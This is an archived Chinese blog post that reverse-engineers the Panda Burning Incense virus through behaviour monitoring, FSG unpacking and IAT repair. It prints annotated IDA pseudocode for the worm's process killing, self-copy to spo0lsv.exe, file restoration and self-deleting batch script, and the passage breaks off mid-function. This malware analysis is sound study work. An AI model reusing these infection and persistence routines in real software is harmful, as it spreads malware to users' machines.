---
title: 熊猫烧香
author: korey0sh1
blog_name: Hexo
blog_url: https://www.korey0sh1.fun/
source_url: https://www.korey0sh1.fun/2025/09/30/%E7%86%8A%E7%8C%AB%E7%83%A7%E9%A6%99
published_at: '2025-09-30'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags:
- 忙里偷闲
summary: 🐕都不学行测申论
license: 版权归原作者所有
content_hash: sha256:7551edde49b5ed50c7a5a13c754166a7c69abd9f5688e6a4e136d99d1ce829ca
---

> **原文标题**：熊猫烧香
> **作者 / 博客**：korey0sh1（[Hexo](https://www.korey0sh1.fun/)）
> **原文链接**：<https://www.korey0sh1.fun/2025/09/30/%E7%86%8A%E7%8C%AB%E7%83%A7%E9%A6%99>
> **发布日期**：2025-09-30 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这B考公是一点都学不下去了，所以鼠鼠决定开一个新坑，学点一直很想学的病毒分析😋

# 0x00.写在一切之前

早在小学的时候，鼠鼠就听信计老师讲过熊猫烧香，那时只觉得这只揣着三根香的panda莫名的喜感🤔

现在，过去的回旋镖镖到了鼠鼠，鼠鼠也有能力和兴趣好好分析一下惹！

# 0x01.基本信息

[样本报告-微步在线云沙箱](https://s.threatbook.com/report/file/40fee2a4be91d9d46cc133328ed41a3bdf9099be5084efbc95c8d0535ecee496)

![](./images/01.webp)

# 0x02.运行下试试欸😋

环境：win7 32位

## 具体表现

### 1、大部分.exe文件图标变成熊猫烧香

![](./images/02.webp)

### 2、被感染的文件夹下出现Desktop_.ini文件，里面记录当前日期

![](./images/03.webp)

### 3、打开任务管理器自动关闭

### 4、打开PChunter，发现可疑进程

![](./images/04.webp)

### 5、发现可疑启动项

![](https://cdn.jsdelivr.net/gh/korey0sh1/clouding@master/data/20250930163509.png)

### 6、存在异常网络连接

![](./images/05.webp)

内网都是139端口，这些外网ip抓包看了看发现都是雅虎、搜狐、google这类浏览器的ip

![](./images/06.webp)

## 行为分析

开火绒安全分析，开始监控

### 1、写入和修改文件

![](./images/07.webp)

xiongmao.exe先在C:\Windows\System32\drivers\下生成可疑文件spo0lsv.exe

![](./images/08.webp)

到处生成Desktop_.ini

![](./images/09.webp)

在C盘根目录下生成setup.exe和autorun.inf

![](./images/10.png)

![](./images/11.png)

autorun.inf里的内容，指定自动启动的文件是C:\setup.exe

![](./images/12.webp)

然后就是到处改.exe文件

![](./images/13.webp)

其中FILE_modified操作我怀疑是文件隐藏之类的，because新创建的文件没一个直接显示的

### 2、注册表&启动项

修改自启动项，查看注册表，可以看到确实是被改成了恶意程序

![](./images/14.webp)

![](./images/15.webp)

修改文件夹属性使其不显示隐藏文件（1：不显示隐藏文件；2：显示；0：数据损坏，无法显示）

![](./images/16.webp)

![](./images/17.webp)

对IE浏览器的一些配置进行修改

![](./images/18.webp)

网络设置

![](./images/19.webp)

看下来，大部分都是自启动和隐藏操作

### 3、进程监控

存在大量查找窗口，怀疑是在检测任务管理器

![](./images/20.webp)

枚举进程，估计是查杀软🤔？

![](./images/21.webp)

别的跨进程读写、快内存读写都挺常规的好像

### 4、网络行为

先内网的139端口连一圈，然后访问一些常见网站

![](./images/22.webp)

### 5、特殊行为

尼玛6.0的火绒剑用的属实不爽，换了一个5.0的

但是5.0的火绒剑开启监控后，一运行熊猫烧香就崩，单独离线版啥的都试了，没啥效果

刚开始怀疑是查找窗口或者是进程枚举把HRSword.exe给杀了🤔

后来一想不是哥们你07年的病毒杀火绒🗡，尊嘟假嘟

等会调试的时候看看

主要是少了这些恶意行为分析，很可惜

![](./images/23.webp)

# 0x03.样本提取

点击运行，把释放在C:\Windows\System32\drivers\spo0lsv.exe提出来

## 查壳

DIE看眼先

![](./images/24.webp)

都是一些基本信息

**FSG2.0**：简单来说就是文件里包含一个运行时“壳”程序，启动时先执行壳。壳负责在程序加载后解压（或解密）被压缩的代码到内存。当解压完成后，壳会跳转到程序的真实入口点（OEP，Original Entry Point），程序继续正常执行。

FSG2.0的壳的话，那就直接OD启动，动调着来脱了

## 脱壳

一般FSG2.0先看有无pushad; popad这些特征汇编

可惜本样本并没有

那就直接追着esp来好了，在push ebp后面直接下断点

![](./images/25.webp)

单步步进下去，存在stos的话就代表存在解密&字节复制操作

![](./images/26.webp)

继续单步，4001c6，获取模块基址；4001d6，获取函数基址，4001d9，填充IAT（导入地址表，类似elf中的got表个人感觉🤔）

![](./images/27.webp)

这边三个跳转一般就意味着解压快结束了(oep一般存放在寄存器里)，在4001d1完成跳转

![](./images/28.webp)

这个就正常多了，用插件dump出来

![](./images/29.webp)

## 修复IAT

使用ImportRec修复IAT

指定好OEP，感觉函数数量不对，循环了几十遍是有得，怎么才3个函数

![](./images/30.webp)

查看IAT表，发现用0x7fffffff把模块隔开了👊

![](./images/31.webp)

改成0后重新修复，选择刚才dump出来的文件修复

![](./images/32.webp)

再次用DIE查看，发现壳已经去掉了

![](./images/33.webp)

# 0x04.静态&动态分析

ida打开，sig选择这个，可以识别出几个Delphi函数

![](./images/34.webp)

查看程序入口start

```c
void __noreturn start()
{
  char v0; // zf
  int v1; // eax
  int v2; // eax
  int v3; // eax
  int v4; // eax
  unsigned int v5[5]; // [esp-Ch] [ebp-2Ch] BYREF
  int v6; // [esp+8h] [ebp-18h]
  _DWORD v7[5]; // [esp+Ch] [ebp-14h]
  int savedregs; // [esp+20h] [ebp+0h] BYREF

  v6 = 0;
  v7[0] = 0;
  Sysinit::__linkproc__ InitExe(dword_40D1C8);
  v5[2] = (unsigned int)&savedregs;
  v5[1] = (unsigned int)&loc_40D669;
  v5[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v5);
  dword_40F7E8[0] = dword_40D678;
  dword_40F7E8[1] = dword_40D67C;
  LOWORD(dword_40F7E8[2]) = word_40D680;        // 设置SEH，win保护机制
  BYTE2(dword_40F7E8[2]) = byte_40D682;
  System::__linkproc__ LStrAsg(&dword_40F7DC, dword_40D68C);// 连接
  System::__linkproc__ LStrAsg(&dword_40F7E0, dword_40D6B0);
  System::__linkproc__ LStrAsg(&dword_40F7E4, dword_40D6D0);
  System::__linkproc__ LStrAsg(&dword_40F7DC, dword_40D700);
  System::__linkproc__ LStrAsg(&dword_40F7E0, dword_40D710);
  System::__linkproc__ LStrAsg(&dword_40F7E4, dword_40D720);
  dword_40F7E8[1] = dword_40D72C;               // 一堆全局/常量复制与字符串赋值
  LOWORD(dword_40F7E8[2]) = word_40D730;
  BYTE2(dword_40F7E8[2]) = byte_40D732;
  dword_40F7E8[1] = dword_40D738;
  LOWORD(dword_40F7E8[2]) = word_40D73C;
  BYTE2(dword_40F7E8[2]) = byte_40D73E;
  dword_40F7E8[1] = dword_40D744;
  LOWORD(dword_40F7E8[2]) = word_40D748;
  BYTE2(dword_40F7E8[2]) = byte_40D74A;
  dword_40F7E8[0] = dword_40D74C;
  dword_40F7E8[1] = dword_40D750;
  LOWORD(dword_40F7E8[2]) = word_40D754;
  BYTE2(dword_40F7E8[2]) = byte_40D756;
  System::__linkproc__ LStrAsg(&dword_40F7E4, dword_40D760);
  dword_40F7E8[1] = dword_40D76C;
  LOWORD(dword_40F7E8[2]) = word_40D770;
  BYTE2(dword_40F7E8[2]) = byte_40D772;
  dword_40F7E8[0] = dword_40D774;
  dword_40F7E8[1] = dword_40D778;
  LOWORD(dword_40F7E8[2]) = word_40D77C;
  BYTE2(dword_40F7E8[2]) = byte_40D77E;
  System::__linkproc__ LStrAsg(&dword_40F7E4, dword_40D788);
  dword_40F7E8[1] = dword_40D794;
  LOWORD(dword_40F7E8[2]) = word_40D798;
  BYTE2(dword_40F7E8[2]) = byte_40D79A;
  dword_40F7E8[1] = dword_40D7A0;
  LOWORD(dword_40F7E8[2]) = word_40D7A4;
  BYTE2(dword_40F7E8[2]) = byte_40D7A6;
  dword_40F7E8[1] = dword_40D7AC;
  LOWORD(dword_40F7E8[2]) = word_40D7B0;
  BYTE2(dword_40F7E8[2]) = byte_40D7B2;
  dword_40F7E8[0] = dword_40D7B4;
  dword_40F7E8[1] = dword_40D7B8;
  LOWORD(dword_40F7E8[2]) = word_40D7BC;
  BYTE2(dword_40F7E8[2]) = byte_40D7BE;
  System::__linkproc__ LStrAsg(&dword_40F7E4, dword_40D7C8);
  dword_40F7E8[1] = dword_40D7D4;
  LOWORD(dword_40F7E8[2]) = word_40D7D8;
  BYTE2(dword_40F7E8[2]) = byte_40D7DA;
  dword_40F7E8[1] = dword_40D7E0;
  LOWORD(dword_40F7E8[2]) = word_40D7E4;
  BYTE2(dword_40F7E8[2]) = byte_40D7E6;
  dword_40F7E8[1] = dword_40D7EC;
  LOWORD(dword_40F7E8[2]) = word_40D7F0;
  BYTE2(dword_40F7E8[2]) = byte_40D7F2;
  dword_40F7E8[1] = dword_40D7F8;
  LOWORD(dword_40F7E8[2]) = word_40D7FC;
  BYTE2(dword_40F7E8[2]) = byte_40D7FE;
  dword_40F7E8[1] = dword_40D804;
  LOWORD(dword_40F7E8[2]) = word_40D808;
  BYTE2(dword_40F7E8[2]) = byte_40D80A;
  dword_40F7E8[0] = dword_40D80C;
  dword_40F7E8[1] = dword_40D810;
  LOWORD(dword_40F7E8[2]) = word_40D814;
  BYTE2(dword_40F7E8[2]) = byte_40D816;
  System::__linkproc__ LStrAsg(&dword_40F7E4, dword_40D820);// 连接
  System::__linkproc__ LStrAsg(&dword_40F7D4, dword_40D830);
  System::__linkproc__ LStrAsg(&dword_40F7D8, dword_40D85C);
  sub_405250(dword_40D8A0, aXboy_0);            // "xboy"
  System::__linkproc__ LStrCmp(dword_40F7D4, v7[0]); //验证？
  if ( !v0 )
    ExitProcess_0(0);
  sub_405250(&unk_40D8DC, aWhboy_0);            // "whboy"
  v1 = System::__linkproc__ LStrCmp(dword_40D908, v6);//验证？
  if ( !v0 )
    ExitProcess_0(0);
  v2 = sub_40819C(v1);                          // 主程序1
  v3 = sub_40D18C(v2);
  sub_40D088(v3);
  while ( GetMessageA(&Msg, 0, 0, 0) )          // windwos消息循环
    DispatchMessageA(&Msg);
  __writefsdword(0, v5[0]);
  v4 = System::__linkproc__ LStrArrayClr(&loc_40D670);
  System::__linkproc__ Halt0(v4);
}
```

这边比较明显的就是 “xboy”和”whboy”（武汉boy ?）两个字符串的验证

od里跟着调一下，感觉像405250像是个解密func，同时栈里面也出现了敏感信息

![](https://cdn.jsdelivr.net/gh/korey0sh1/clouding@master/data/20251001161411.png)

405250点进去一个异或贴脸，那decode是跑不了了

```c
......
if ( v3 > 0 )
    {
      v4 = 1;
      do
      {
        v6 = unknown_libname_75(v10);
        unknown_libname_70(&v9, *(unsigned __int8 *)(v14 + v4 - 1) ^ (*(unsigned __int8 *)(v10 + v4 % v6) % 0xAu));
        System::__linkproc__ LStrCat(&v11, v9);
        ++v4;
        --v3;
      }
      while ( v3 );
    }
......
```

## sub_40819c

首先进入主函数1，把几个自命名的函数先说一下

### sub_4053ac

此函数的返回值为固定返回C:\Windows\System32，故重命名为 GetSystemDirectory

```c
int __fastcall GetSystemDirectory(int *a1)
{
  int result; // eax
  CHAR Buffer[268]; // [esp+0h] [ebp-10Ch] BYREF

  GetSystemDirectoryA(Buffer, 0x104u);
  unknown_libname_112(a1, Buffer, 261);
  result = unknown_libname_113(*a1);
  if ( *(_BYTE *)(*a1 + result - 1) != '\\' )
    return System::__linkproc__ LStrCat(a1, &dword_405400);
  return result;
}
```

### sub_405fc4

此函数的功能为kill指定进程，故重命名为VirusKiller

```c
_DWORD *__fastcall VirusKiller(int a1)
{
  _DWORD *v1; // ebx
  void *hObject; // esi
  bool i; // al
  char v4; // zf
  int v6; // [esp-10h] [ebp-158h]
  unsigned int v7[5]; // [esp-Ch] [ebp-154h] BYREF
  int v8; // [esp+8h] [ebp-140h] BYREF
  int v9; // [esp+Ch] [ebp-13Ch] BYREF
  int v10; // [esp+10h] [ebp-138h] BYREF
  int v11; // [esp+14h] [ebp-134h] BYREF
  int v12; // [esp+18h] [ebp-130h] BYREF
  _DWORD v13[9]; // [esp+1Ch] [ebp-12Ch] BYREF
  int v14; // [esp+40h] [ebp-108h] BYREF
  int v15; // [esp+144h] [ebp-4h] BYREF
  int savedregs; // [esp+148h] [ebp+0h] BYREF

  v12 = 0;
  v10 = 0;
  v9 = 0;
  v8 = 0;
  v11 = 0;
  v15 = a1;
  System::__linkproc__ LStrAddRef(a1);
  v1 = v13;
  v7[2] = (unsigned int)&savedregs;
  v7[1] = (unsigned int)&loc_4060F6;
  v7[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)v7);
  hObject = (void *)unknown_libname_114(2, 0);
  v13[0] = 296;
  for ( i = unknown_libname_115(hObject, v13) != 0; i; i = unknown_libname_116(hObject, v13) != 0 )
  {
    unknown_libname_93(v15, &v11);
    sub_405E98(v11, &v12);
    v6 = v12;
    unknown_libname_112(&v8, &v14, 260);
    unknown_libname_93(v8, &v9);
    sub_405E98(v9, &v10);
    System::__linkproc__ LStrCmp(v6, v10);
    if ( v4 )
    {
      v1 = (_DWORD *)sub_405FA4(v13[2]);
      CloseHandle_0(hObject);
      goto LABEL_7;
    }
  }
  CloseHandle_0(hObject);
  LOBYTE(v1) = 1;
LABEL_7:
  __writefsdword(0, v7[0]);
  System::__linkproc__ LStrArrayClr(&loc_4060FD);
  System::__linkproc__ LStrClr(&v15);
  return v1;
}
```

### sub_407B68

此函数的功能为写入bat批处理文件的操作以及启动未被感染的程序，故将名称变更为writebatfile

```c
int writebatfile()
{
  int v0; // eax
  int v1; // eax
  int _:try1_; // eax
  int v3; // eax
  int v4; // eax
  int v5; // eax
  int v6; // eax
  int v7; // eax
  int v8; // eax
  int v9; // eax
  int v10; // eax
  int v11; // eax
  int v12; // eax
  int v13; // eax
  int _:try2_; // eax
  int v15; // eax
  int _del_%0_; // eax
  int v17; // eax
  int v18; // eax
  const CHAR *lpCmdLine; // eax
  char *ExceptionList; // [esp-Ch] [ebp-214h] BYREF
  void *v22; // [esp-8h] [ebp-210h]
  int *v23; // [esp-4h] [ebp-20Ch]
  int v24; // [esp+4h] [ebp-204h] BYREF
  int v25[2]; // [esp+Ch] [ebp-1FCh] BYREF
  int v26; // [esp+14h] [ebp-1F4h] BYREF
  int v27; // [esp+1Ch] [ebp-1ECh] BYREF
  int v28; // [esp+24h] [ebp-1E4h] BYREF
  int v29; // [esp+2Ch] [ebp-1DCh] BYREF
  int v30; // [esp+30h] [ebp-1D8h] BYREF
  int v31; // [esp+34h] [ebp-1D4h] BYREF
  _BYTE v32[460]; // [esp+38h] [ebp-1D0h] BYREF
  int v33; // [esp+204h] [ebp-4h] BYREF
  int savedregs; // [esp+208h] [ebp+0h] BYREF

  v23 = &savedregs;
  v22 = &loc_407E31;
  ExceptionList = (char *)NtCurrentTeb()->NtTib.ExceptionList;
  __writefsdword(0, (unsigned int)&ExceptionList);
  System::Randomize();
  GetTempDir(&v31);                             // 临时路径——C:\Users\ADMINI~1\AppData\Local\Temp\
  v0 = unknown_libname_39(100);
  sub_40576C(v0, &v30);
  System::__linkproc__ LStrCatN(&v33, 3);       // 路径拼接"C:\Users\ADMINI~1\AppData\Local\Temp\$$.bat"
  System::__linkproc__ Assign(v32, v33);        // 连接
  *off_40E2BC = 2;
  v1 = System::__linkproc__ RewritText(v32);    // 写入模式打开，准备写入
  System::__linkproc__ _IOTest(v1);
  _:try1_ = System::__linkproc__ WriteLString((int)v32, (int)aTry1);// ":try1"
  v3 = System::__linkproc__ WriteLn(_:try1_);
  System::__linkproc__ _IOTest(v3);
  ExceptionList = aDel;                         // "del \""
  System::ParamStr(0);
  System::__linkproc__ LStrCatN(&v29, 3);       // 获取本程序路径
  v4 = System::__linkproc__ WriteLString((int)v32, v29);
  v5 = System::__linkproc__ WriteLn(v4);
  System::__linkproc__ _IOTest(v5);
  ExceptionList = aIfExist;                     // "if exist \""
  System::ParamStr(0);
  System::__linkproc__ LStrCatN(&v28, 4);       // 获取本程序路径
  v6 = System::__linkproc__ WriteLString((int)v32, v28);
  v7 = System::__linkproc__ WriteLn(v6);
  System::__linkproc__ _IOTest(v7);
  ExceptionList = aRen;                         // "ren \""
  System::ParamStr(0);
  System::ParamStr(0);
  sub_405534(v25[1], &v26);
  System::__linkproc__ LStrCatN(&v27, 8);
  v8 = System::__linkproc__ WriteLString((int)v32, v27);
  v9 = System::__linkproc__ WriteLn(v8);
  System::__linkproc__ _IOTest(v9);
  ExceptionList = aIfExist;                     // "if exist \""
  System::ParamStr(0);
  System::__linkproc__ LStrCatN(v25, 5);
  v10 = System::__linkproc__ WriteLString((int)v32, v25[0]);
  v11 = System::__linkproc__ WriteLn(v10);
  System::__linkproc__ _IOTest(v11);
  ExceptionList = (char *)::ExceptionList;
  System::ParamStr(0);
  System::__linkproc__ LStrCatN(&v24, 3);
  v12 = System::__linkproc__ WriteLString((int)v32, v24);
  v13 = System::__linkproc__ WriteLn(v12);
  System::__linkproc__ _IOTest(v13);
  _:try2_ = System::__linkproc__ WriteLString((int)v32, (int)aTry2);// ":try2"
  v15 = System::__linkproc__ WriteLn(_:try2_);
  System::__linkproc__ _IOTest(v15);
  _del_%0_ = System::__linkproc__ WriteLString((int)v32, (int)aDel0);// "del %0"
  v17 = System::__linkproc__ WriteLn(_del_%0_);
  System::__linkproc__ _IOTest(v17);
  v18 = System::__linkproc__ Close(v32);
  System::__linkproc__ _IOTest(v18);
  ExceptionList = 0;
  lpCmdLine = (const CHAR *)System::__linkproc__ LStrToPChar(v33);
  WinExec(lpCmdLine, (UINT)ExceptionList);      // 运行bat文件
  __writefsdword(0, (unsigned int)v22);
  System::__linkproc__ LStrArrayClr(&loc_407E38);
  return System::__linkproc__ LStrClr(&v33);
}
```

### 具体流程

![](./images/35.webp)

于当前目录下生成Desktop_.ini，生成C:\Windows\System32\drivers\spo0lsv.exe（如果本身为C:\Windows\System32\drivers\spo0lsv.exe，则跳过）

```c
v35 = &savedregs;
  v34[1] = (unsigned int)&loc_408781;
  v34[0] = (unsigned int)NtCurrentTeb()->NtTib.ExceptionList;// 设置SEH
  __writefsdword(0, (unsigned int)v34);
  System::ParamStr(0);                          // 在 Delphi / Borland C++ 这类环境里，ParamStr(0) 是一个函数调用，作用是获取 程序的命令行参数。
                                                //
                                                // ParamStr(N) 用来获取第 N 个命令行参数：
                                                //
                                                // ParamStr(0) 返回 当前程序自身的完整路径（可执行文件名）。
                                                //
                                                // ParamStr(1) 返回 第 1 个命令行参数（如果有）。
                                                //
                                                // ParamStr(2) 返回第 2 个参数，以此类推。
  unknown_libname_89(v55[1], &System::AnsiString);
  System::__linkproc__ LStrCat(&System::AnsiString, aDesktopIni);// "Desktop_.ini"
  if ( (unsigned __int8)Sysutils::FileExists(System::AnsiString) )// 检查当前文件夹下是否存在Desktop_.ini
  {
    System::ParamStr(0);
    unknown_libname_89(v54[1], v55);
    System::__linkproc__ LStrCat(v55, aDesktopIni);// "Desktop_.ini"
    lpFileName = (const CHAR *)System::__linkproc__ LStrToPChar(v55[0]);
    SetFileAttributesA(lpFileName, 0x80u);      // 将文件属性设置成FILE_ATTRIBUTE_NORMAL
    Sleep(1u);
    System::ParamStr(0);
    unknown_libname_89(v53[2], v54);
    System::__linkproc__ LStrCat(v54, aDesktopIni);// "Desktop_.ini"
    lpFileName_1 = (const CHAR *)System::__linkproc__ LStrToPChar(v54[0]);
    DeleteFileA(lpFileName_1);                  // 删除当前文件夹下的Desktop_.ini
  }
  System::ParamStr(0);
  sub_407650(v53[1], &v64, a1, a2, p_Msg);      // 读取一参的文件，存放在二参指向的地址中
  System::__linkproc__ LStrClr(&v63);
  for ( i = unknown_libname_113(v64); i > 0 && *(_BYTE *)(v64 + i - 1); --i )// unknown_libname_113()像是strlen的样子
  {
    unknown_libname_108((int)v53);
    System::__linkproc__ LStrCat3(&v63, v53[0], v63);
  }
  if ( !v63 )                                   // 如果v63为空，择进入if分支，前面对v63进行了什么操作实在没看出来艹
  {
    System::ParamStr(0);
    Sysutils::AnsiUpperCase(v52[2]);            // 字符变大写
    n128 = v52[3];
    GetSystemDirectory((int *)&v51);            // 获取C:\Windows\System32\系统路径
    v32 = v51;
    ExceptionList = (struct _EXCEPTION_REGISTRATION_RECORD *)aDrivers;// "drivers\\"
    spo0lsv.exe = spo0lsv_exe;                  // "spo0lsv.exe"
    System::__linkproc__ LStrCatN(v52, 3);      // 拼接生成病毒路径C:\Windows\System32\drivers\spo0lsv.exe
    Sysutils::AnsiUpperCase(v52[0]);            // 病毒路径转大写
    System::__linkproc__ LStrCmp(n128, v52[1]); // 比较病毒生成路径和程序运行路径是否相等，不一致时于系统目录创建样本
    if ( !v6 )
    {
      VirusKiller((int)spo0lsv_exe);            // kill掉"spo0lsv.exe"进程
      VirusKiller((int)spo0lsv_exe);            // "spo0lsv.exe"
      n128 = 128;
      GetSystemDirectory((int *)&v49);          // 获取C:\Windows\System32\系统路径
      v32 = v49;
      ExceptionList = (struct _EXCEPTION_REGISTRATION_RECORD *)aDrivers;// "drivers\\"
      System::__linkproc__ LStrCatN(&v50, 3);   // 拼接生成病毒路径C:\Windows\System32\drivers\spo0lsv.exe
      n5 = (const CHAR *)System::__linkproc__ LStrToPChar(v50);// 字符串类型转换
      SetFileAttributesA(n5, (DWORD)spo0lsv_exe);// "spo0lsv.exe"
      Sleep(1u);                                // 休眠
      spo0lsv.exe = 0;
      GetSystemDirectory(&n9);                  // 获取C:\Windows\System32\系统路径
      n10 = n9;
      drivers__ = aDrivers;                     // "drivers\\"
      System::__linkproc__ LStrCatN(&v48, 3);   // 拼接生成病毒路径C:\Windows\System32\drivers\spo0lsv.exe
      n1 = (const CHAR *)System::__linkproc__ LStrToPChar(v48);// 字符串类型转换
      System::ParamStr(0);
      n2 = (const CHAR *)System::__linkproc__ LStrToPChar(v46[1]);// 程序执行路径字符串类型转换
      CopyFileA(n2, n1, (BOOL)spo0lsv_exe);     // 把病毒程序从运行路径复制为C:\Windows\System32\drivers\
                                                // spo0lsv.exe，并设置FailIfExists=false,即如果目标文件存在则覆盖
      ExceptionList_1 = 1;
      GetSystemDirectory(&v45);                 // 获取C:\Windows\System32\系统路径
      System::__linkproc__ LStrCatN(v46, 3);    // 拼接生成病毒路径C:\Windows\System32\drivers\spo0lsv.exe
      n3 = (const CHAR *)System::__linkproc__ LStrToPChar(v46[0]);// 字符串类型转换
      WinExec(n3, (UINT)spo0lsv_exe);           // 运行C:\Windows\System32\drivers\spo0lsv.exe
      ExitProcess_0(0);                         // 结束进程
    }
  }
```

若运行程序为源病毒程序，删除源病毒程序，重新生成C:\Windows\System32\drivers\spo0lsv.exe

```c
if ( !(unsigned __int8)sub_405458(spo0lsv_exe) )// 判断当前进程是否是源病毒，如果是，则进入
    {
      n128 = 128;
      GetSystemDirectory((int *)&v42);          // 获取C:\Windows\System32\系统路径
      v32 = v42;
      ExceptionList = (struct _EXCEPTION_REGISTRATION_RECORD *)aDrivers;// "drivers\\"
      System::__linkproc__ LStrCatN(&v43, 3);
      lpFileName_2 = (const CHAR *)System::__linkproc__ LStrToPChar(v43);
      SetFileAttributesA(lpFileName_2, (DWORD)spo0lsv_exe);// 设置spo0lsv.exe属性
      Sleep(1u);                                // 休眠
      GetSystemDirectory((int *)&uCmdShow);     // 获取C:\Windows\System32\系统路径
      spo0lsv.exe = (char *)uCmdShow;
      System::__linkproc__ LStrCatN(&v41, 3);   // 拼接生成病毒路径C:\Windows\System32\drivers\spo0lsv.exe
      lpFileName_3 = (const CHAR *)System::__linkproc__ LStrToPChar(v41);// 格式转换
      DeleteFileA(lpFileName_3);                // 删除源病毒
      n14 = unknown_libname_113(v64);           // 获取源病毒大小
      System::__linkproc__ LStrDelete(&v64, n14 - v59, v59);
      n10 = unknown_libname_113(v64);           // 获取源病毒大小
      v19 = unknown_libname_113(v64);
      System::__linkproc__ LStrDelete(&v64, v19, n10);
      System::__linkproc__ LStrLAsg(&v61, v64); // 获取字符串信息
      n10 = (int)&savedregs;
      drivers__ = (char *)&loc_408730;
      ExceptionList_1 = (int)NtCurrentTeb()->NtTib.ExceptionList;
      __writefsdword(0, (unsigned int)&ExceptionList_1);
      GetSystemDirectory(&v38);                 // 获取C:\Windows\System32\系统路径
      System::__linkproc__ LStrCatN(&v39, 3);   // 拼接生成病毒路径C:\Windows\System32\drivers\spo0lsv.exe
      System::__linkproc__ Assign(v57, v39);
      *off_40E2BC = 2;
      n15 = System::__linkproc__ RewritText(v57);// 以写入模式打开C:\Windows\System32\drivers\spo0lsv.exe
      System::__linkproc__ _IOTest(n15);
      n16 = System::__linkproc__ WriteLString((int)v57, v61);// 以附加模式写入
      v22 = System::__linkproc__ Flush(n16);
      System::__linkproc__ _IOTest(v22);
      v23 = System::__linkproc__ Close(v57);
      System::__linkproc__ _IOTest(v23);
      n10 = 1;
      GetSystemDirectory((int *)&drivers___1);  // 获取C:\Windows\System32\系统路径
      drivers__ = drivers___1;
      ExceptionList_1 = (int)aDrivers;          // "drivers\\"
      System::__linkproc__ LStrCatN(&v37, 3);   // 拼接生成病毒路径C:\Windows\System32\drivers\spo0lsv.exe
      n4 = (const CHAR *)System::__linkproc__ LStrToPChar(v37);// 字符串类型转换
      WinExec(n4, (UINT)spo0lsv.exe);           // 运行病毒程序
      __writefsdword(0, (unsigned int)ExceptionList);
    }
    ExitProcess_0(0);                           // 退出
```

若运行程序为被感染程序，将源文件从被感染的文件中提取出来并覆写被感染的文件。于临时目录生成bat批处理文件，删除被感染的文件，直接结束进程

```c
n11 = unknown_libname_113((int)v63);          // 如果运行的是被感染的程序，并非源病毒程序，走这个分支
  System::__linkproc__ LStrDelete(&v64, i, n11);// 删除字符
  if ( (int)__linkproc__ LStrPos(dword_4087D8, v63) > 0 )// 查找字符串
  {
    __linkproc__ LStrPos(dword_4087D8, v63);    // 查找字符串
    System::__linkproc__ LStrCopy(&v60);        // 把被感染的程序名的字符串拷贝，具体是Whboy+程序名
    System::__linkproc__ LStrDelete(&v60, 1, 5);// 删除拷贝中的Whboy
    __linkproc__ LStrPos(&dword_4087E4, v60);   // 查找字符串
    System::__linkproc__ LStrCopy(&v62);        // 把去除了Whboy前缀的字符串拷贝回来
    n6 = __linkproc__ LStrPos(&dword_4087E4, v60);// 查找字符串信息
    System::__linkproc__ LStrDelete(&v60, 1, n6);// 删除字符串信息
    v59 = unknown_libname_91(v60);
    n128 = (int)&savedregs;
    v32 = &loc_40857A;
    ExceptionList = NtCurrentTeb()->NtTib.ExceptionList;// 临时异常记录
    __writefsdword(0, (unsigned int)&ExceptionList);
    System::__linkproc__ Assign(v58, v62);      // 绑定目标文件路径
    *off_40E2BC = 2;
    n7 = System::__linkproc__ RewritText(v58);  // 以写入模式打开当前文件
    System::__linkproc__ _IOTest(n7);           // 测试IO功能
    unknown_libname_113(v64);                   // 读取被感染病毒文件的大小
    System::__linkproc__ LStrCopy(&v44);        // 将源文件从被感染的文件中提取出来
    n12 = System::__linkproc__ WriteLString((int)v58, v44);// 以附加方式写入，使被感染的文件被刷新成未被感染的文件
    n13 = System::__linkproc__ Flush(n12);      // 刷新缓冲区
    System::__linkproc__ _IOTest(n13);
    v15 = System::__linkproc__ Close(v58);
    System::__linkproc__ _IOTest(v15);
    __writefsdword(0, (unsigned int)ExceptionList);
    writebatfile();                             // 生成bat文件并运行，删除旧文件，直接跳到下面结束进程
```

## sub_0x40d18c

### sub_40a5b0

创建了多线程

![](./images/36.webp)

进去一看，是个循环遍历的操作

![](./images/37.webp)

#### sub_409348

好家伙，进去一看全是各种文件夹字符串

![](./images/38.webp)

定位到核心代码段，所以可得此处功能为遍历目录，创建Desktop_.ini

```c
      System::__linkproc__ LStrCatN(v94, 3);
      if ( !(unsigned __int8)Sysutils::FileExists(v94[0]) )// 当前目录下是否存在Desktop_.ini，若不存在
      {
        n128_3 = 128;
        System::AnsiString_1 = n128_1;
        ExceptionList = (struct _EXCEPTION_REGISTRATION_RECORD *)System::AnsiString;
        __Desktop_.ini = (int *)aDesktopIni_1;  // "\\Desktop_.ini"
        System::__linkproc__ LStrCatN(&v82, 3); // 路径拼接
        lpFileName = (const CHAR *)System::__linkproc__ LStrToPChar(v82);
        SetFileAttributesA(lpFileName, (DWORD)ExceptionList);// 设置属性
        Sleep(1u);
        GetLocalTime(&SystemTime);              // 获取当前时间
        sub_40576C(SystemTime.wYear, (int)&ExceptionList_2);// 年
        ExceptionList = ExceptionList_2;
        __Desktop_.ini = _Desktop__ini;
        sub_40576C(SystemTime.wMonth, (int)&__Desktop_.ini_3);// 月
        __Desktop_.ini_2 = __Desktop_.ini_3;
        ExceptionList_1 = (struct _EXCEPTION_REGISTRATION_RECORD *)_Desktop__ini;
        sub_40576C(SystemTime.wDay, (int)&dwFileAttributes_3);// 日
        dwFileAttributes_1 = dwFileAttributes_3;
        System::__linkproc__ LStrCatN(&v101, 5);
        System::__linkproc__ LStrCatN(&v78, 3);
        Mxdsql::ShowSQLWindow(v101, v78);       // 创建并写入日期
        System::__linkproc__ LStrCatN(&v77, 3);
        lpFileName_1 = (const CHAR *)System::__linkproc__ LStrToPChar(v77);
        SetFileAttributesA(lpFileName_1, dwFileAttributes_1);// 设置文件属性
        Sleep(1u);
LABEL_32:
        System::__linkproc__ LStrCat3(&n128, n128_1, System::AnsiString);
        sub_409348(n128, a2, a3, a4);           // 自循环
LABEL_59:
        Sleep(0x14u);
        goto LABEL_60;
      }                                         // 此处是存在Desktop_.ini，把其时间读取，与当前时间比对，若不相等，写入当前时间
      n128_3 = (int)n128_1;
      System::AnsiString_1 = (char *)System::AnsiString;
